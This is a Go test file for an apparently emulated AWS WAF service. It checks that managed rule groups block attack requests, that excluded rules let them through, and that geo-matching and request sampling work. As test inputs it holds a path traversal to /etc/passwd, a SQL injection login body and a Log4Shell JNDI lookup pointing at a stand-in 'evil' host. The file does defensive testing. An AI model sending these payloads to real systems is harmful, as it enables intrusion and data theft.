package wafassoc

import (
	"bytes"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestB4ManagedRuleGroupsGeoAndSampledRequests(t *testing.T) {
	svc := NewService(nil)

	// CommonRuleSet LFI
	reqLFI := httptest.NewRequest(http.MethodGet, "/files/../../etc/passwd", nil)
	if !evalManagedRuleGroup(&ManagedRuleGroupStatement{Name: "AWSManagedRulesCommonRuleSet"}, reqLFI, nil, "1.2.3.4") {
		t.Fatalf("expected CommonRuleSet to block LFI")
	}
	if evalManagedRuleGroup(&ManagedRuleGroupStatement{
		Name:          "AWSManagedRulesCommonRuleSet",
		ExcludedRules: []ExcludedRule{{Name: "GenericLFI_URIPATH"}},
	}, reqLFI, nil, "1.2.3.4") {
		t.Fatalf("expected ExcludedRules to allow LFI")
	}

	// SQLi
	reqSQL := httptest.NewRequest(http.MethodPost, "/login", nil)
	if !evalManagedRuleGroup(&ManagedRuleGroupStatement{Name: "AWSManagedRulesSQLiRuleSet"}, reqSQL, []byte(`user=admin' OR '1'='1`), "1.2.3.4") {
		t.Fatalf("expected SQLiRuleSet to block SQLi")
	}

	// KnownBadInputs (Log4J)
	reqJ := httptest.NewRequest(http.MethodGet, "/search?q=${jndi:ldap://evil}", nil)
	if !evalManagedRuleGroup(&ManagedRuleGroupStatement{Name: "AWSManagedRulesKnownBadInputsRuleSet"}, reqJ, nil, "1.2.3.4") {
		t.Fatalf("expected KnownBadInputs to block Log4J")
	}

	// IP Reputation
	reqIP := httptest.NewRequest(http.MethodGet, "/", nil)
	if !evalManagedRuleGroup(&ManagedRuleGroupStatement{Name: "AWSManagedRulesAmazonIpReputationList"}, reqIP, nil, "198.51.100.66") {
		t.Fatalf("expected IP reputation list to block bad IP")
	}

	// GeoMatch
	reqGeo := httptest.NewRequest(http.MethodGet, "/", nil)
	reqGeo.Header.Set("CloudFront-Viewer-Country", "BR")
	if !evalGeoMatch(&GeoMatchStatement{CountryCodes: []string{"BR", "PT"}}, reqGeo) {
		t.Fatalf("expected GeoMatch to match BR")
	}

	// Sampled Requests
	svc.recordSample("s1", "arn:aws:wafv2:us-east-1:111111111111:regional/webacl/a/1", "rule-1", "BLOCK", "1.2.3.4", reqLFI)
	list := svc.getSampledRequests("s1", "arn:aws:wafv2:us-east-1:111111111111:regional/webacl/a/1", 10)
	if len(list) != 1 || list[0].Action != "BLOCK" || !strings.Contains(list[0].Request.URI, "passwd") {
		t.Fatalf("unexpected sampled requests: %+v", list)
	}
	_ = bytes.NewReader(nil)
}
